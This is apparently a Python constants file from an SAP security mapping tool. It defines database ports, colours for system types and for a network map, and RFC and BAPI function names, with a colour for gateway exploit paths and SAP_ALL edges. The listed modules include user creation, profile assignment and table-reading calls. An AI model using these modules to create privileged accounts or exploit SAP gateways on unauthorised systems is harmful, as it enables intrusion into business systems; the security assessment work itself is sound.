    7210,                   # MaxDB
    1433,                   # MSSQL
    1521,                   # Oracle
    50000,                  # DB2
]


# ---------------------------------------------------------------------------
# System type colors (matches SAPology pill convention)
# ---------------------------------------------------------------------------

SYSTEM_TYPE_COLORS = {
    "ABAP":            "#0070f2",
    "JAVA":            "#d27700",
    "ABAP+JAVA":       "#0070f2",  # split with orange in rendering
    "BUSINESSOBJECTS": "#8b47d7",
    "CLOUD_CONNECTOR": "#046c7a",
    "CONTENT_SERVER":  "#256f3a",
    "SAPROUTER":       "#788fa6",
    "WEB_DISPATCHER":  "#4d9eb6",   # softer cyan — matches the
                                      # "front-end-only" semantics; close
                                      # to SAProuter but cool, not warm
    "MDM":             "#5d36ff",
    "HANA":            "#aa0808",
    "MAXDB":           "#e07900",
    "MSSQL":           "#2f5ea0",
    "ORACLE":          "#c74634",
    "DB2":             "#054ada",
}

# Map colors
MAP_BG_COLOR = "#1a1a2e"
MAP_NODE_FILL = "#16213e"
MAP_NODE_BORDER_DEFAULT = "#2ecc71"
MAP_NODE_BORDER_CRITICAL = "#8b0000"    # dark red
MAP_NODE_FILL_PRD = "#4a1a1a"           # red-tinted fill for production
MAP_NODE_FILL_NONPROD = "#4a3a1a"       # orange-tinted fill for non-production
MAP_EDGE_SAP_ALL = "#e74c3c"            # red edge for SAP_ALL connections
MAP_EDGE_NO_SAP_ALL = "#5dade2"         # blue edge for regular connections
MAP_EDGE_GW_EXPLOIT = "#ff6b35"         # orange for GW exploit paths


# ---------------------------------------------------------------------------
# RFC Check function parameters
# ---------------------------------------------------------------------------

RFC_CHECK_FM = "/SDF/RFC_CHECK"
RFC_CHECK_PARAMS = {
    "IV_LOGON": "X",
    "IV_PING": "X",
    "IV_LATENCY": "X",
}
RFC_LOGON_SUCCESS_TEXT = "RFC Logon successful."

# BAPI function module names
BAPI_USER_CREATE = "BAPI_USER_CREATE1"
BAPI_USER_DELETE = "BAPI_USER_DELETE"
BAPI_USER_GET_DETAIL = "BAPI_USER_GET_DETAIL"
BAPI_USER_PROFILES_ASSIGN = "BAPI_USER_PROFILES_ASSIGN"
DEST_RFC_TCPIP_CREATE = "DEST_RFC_TCPIP_CREATE"
RFC_READ_TABLE = "RFC_READ_TABLE"
CNV_MBT_SHELL_GET_CLIENTS = "CNV_MBT_SHELL_GET_CLIENTS"


# ---------------------------------------------------------------------------
# RSRFCCHK (RFC connectivity check program)
# ---------------------------------------------------------------------------

RSRFCCHK_PROGRAM = "RSRFCCHK"
RSRFCCHK_JOB_NAME = "SAPMAP_RFCCHK"
RSRFCCHK_EXTERNAL_USER = "SAPMAP"
